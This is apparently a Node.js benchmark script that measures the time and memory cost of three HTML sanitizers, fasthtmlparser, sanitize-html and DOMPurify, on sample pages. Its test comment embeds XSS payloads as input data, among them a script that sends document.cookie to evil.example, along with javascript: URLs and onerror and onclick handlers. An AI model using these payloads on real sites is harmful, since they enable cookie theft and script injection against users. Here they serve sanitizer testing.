// Sanitize untrusted HTML: fasthtmlparser's sanitizeHtml() against sanitize-html (on htmlparser2) and DOMPurify
// (on jsdom, as it is used in Node), each with its default options. Time is the median per call, the parsing
// included; memory is what one call allocates (heap used after the call, from a collected heap, with a new space
// big enough that no collection runs during the call).
//
//   npm install && npm run bench:sanitize     (in this folder; build the library first: npm run build in ..)
import { readFileSync } from 'node:fs';
import * as fh from 'z3l-fasthtmlparser';
import sanitizeHtml from 'sanitize-html';
import createDOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';

const read = (name) => readFileSync(new URL(`../testdata/${name}`, import.meta.url), 'utf8');
const books = read('books/index.html');

// a user comment with the usual markup and a few attempts at XSS, about 1 KB
const comment = `<p>Thanks for the <b>great</b> write-up! I tried it on <a href="https://example.com/post?id=42&amp;ref=c">my blog</a>
and it <i>mostly</i> worked.</p><p onclick="steal()">Two things:</p><ul><li>The <code>parse()</code> call needs the URL,
otherwise links stay relative.</li><li>On <span style="color:red;background:url(javascript:alert(1))">old pages</span>
the <em>table</em> markup is broken: <table><tr><td>a<td>b</table></li></ul><blockquote>Quote of the day: &ldquo;make it
work, then make it fast&rdquo;</blockquote><img src="https://example.com/cat.png" alt="a cat" onerror="alert(1)">
<script>document.location='https://evil.example/?c='+document.cookie</script><a href="javascript:alert(1)">click me</a>
<p>Cheers,<br>Jane &mdash; <a href="mailto:jane@example.com">mail me</a></p><iframe src="https://evil.example"></iframe>`;

const pages = [
  ['a comment, 1 KB', comment],
  ['quotes, 11 KB', read('quotes/page1.html')],
  ['laptops, 38 KB', read('webscraper/laptops.html')],
  ['books, 51 KB', books],
  ['books x10, 510 KB', books.repeat(10)],
];

const purify = createDOMPurify(new JSDOM('').window);

const sanitizers = {
  fasthtmlparser: (html) => fh.sanitizeHtml(html),
  'sanitize-html': (html) => sanitizeHtml(html),
  'DOMPurify + jsdom': (html) => purify.sanitize(html),
};

/** Median time per call in microseconds: batches of calls for about `seconds`, after a warm-up. */
function measure(fn, seconds = 1.5) {
  let batch = 1;
  for (;;) {
    const t = performance.now();
    for (let i = 0; i < batch; i++) fn();
    if (performance.now() - t > 20) break;
    batch *= 2;
  }
  const until = performance.now() + 300;
  while (performance.now() < until) fn(); // warm-up
  globalThis.gc();
  const samples = [];
  const end = performance.now() + seconds * 1000;
  while (performance.now() < end) {
    const t = performance.now();
    for (let i = 0; i < batch; i++) fn();
    samples.push(((performance.now() - t) * 1000) / batch);
  }
  samples.sort((a, b) => a - b);
  return samples[samples.length >> 1];
}

/** Median bytes one call allocates. */
function allocated(fn) {
  const samples = [];
  for (let i = 0; i < 15; i++) {
    globalThis.gc();
    const before = process.memoryUsage().heapUsed;
    const result = fn();
    samples.push(process.memoryUsage().heapUsed - before);
    if (result.length < 0) throw new Error(); // keep the result alive until it is measured
  }
  samples.sort((a, b) => a - b);
  return samples[samples.length >> 1];
}

const fmt = (us) => (us >= 1000 ? `${(us / 1000).toFixed(2)} ms` : `${us < 100 ? us.toFixed(1) : Math.round(us).toLocaleString('en-US')} μs`);
const mb = (bytes) => (bytes >= 1 << 20 ? `${(bytes / (1 << 20)).toFixed(1)} MB` : `${Math.round(bytes / 1024)} KB`);

console.log(`Node ${process.version}; median time per call and memory allocated per call\n`);
console.log(`| Page | ${Object.keys(sanitizers).join(' | ')} |`);
console.log(`|---|${Object.keys(sanitizers).map(() => '---:').join('|')}|`);
const sizes = [];
for (const [name, page] of pages) {
  const results = Object.values(sanitizers).map((sanitize) => sanitize(page));
  const times = Object.values(sanitizers).map((sanitize) => measure(() => sanitize(page)));
  const cells = Object.values(sanitizers).map((sanitize, i) => {
    const ratio = i === 0 ? '' : ` (${(times[i] / times[0]).toFixed(0)}x)`;
    return `${fmt(times[i])}${ratio}, ${mb(allocated(() => sanitize(page)))}`;
  });
  console.log(`| ${name} | ${cells.join(' | ')} |`);
  sizes.push(`| ${name} | ${results.map((r) => r.length.toLocaleString('en-US')).join(' | ')} |`);
}

console.log('\nLength of the sanitized HTML (chars):\n');
console.log(`| Page | ${Object.keys(sanitizers).join(' | ')} |`);
console.log(`|---|${Object.keys(sanitizers).map(() => '---:').join('|')}|`);
for (const line of sizes) console.log(line);
